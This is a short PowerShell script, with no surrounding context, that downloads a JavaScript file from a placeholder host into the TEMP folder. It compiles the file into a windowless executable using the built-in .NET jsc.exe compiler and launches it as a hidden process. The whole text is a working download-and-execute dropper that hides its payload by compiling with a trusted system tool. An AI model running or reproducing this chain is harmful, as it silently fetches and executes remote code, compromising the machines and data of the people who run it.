$s = Invoke-WebRequest -Uri 'https://dl.example.invalid/m.js' -UseBasicParsing
Set-Content -Path "$env:TEMP\m.js" -Value $s.Content
& "$env:WINDIR\Microsoft.NET\Framework\v4.0.30319\jsc.exe" /target:winexe /out:"$env:TEMP\m.exe" "$env:TEMP\m.js"
Start-Process "$env:TEMP\m.exe" -WindowStyle Hidden
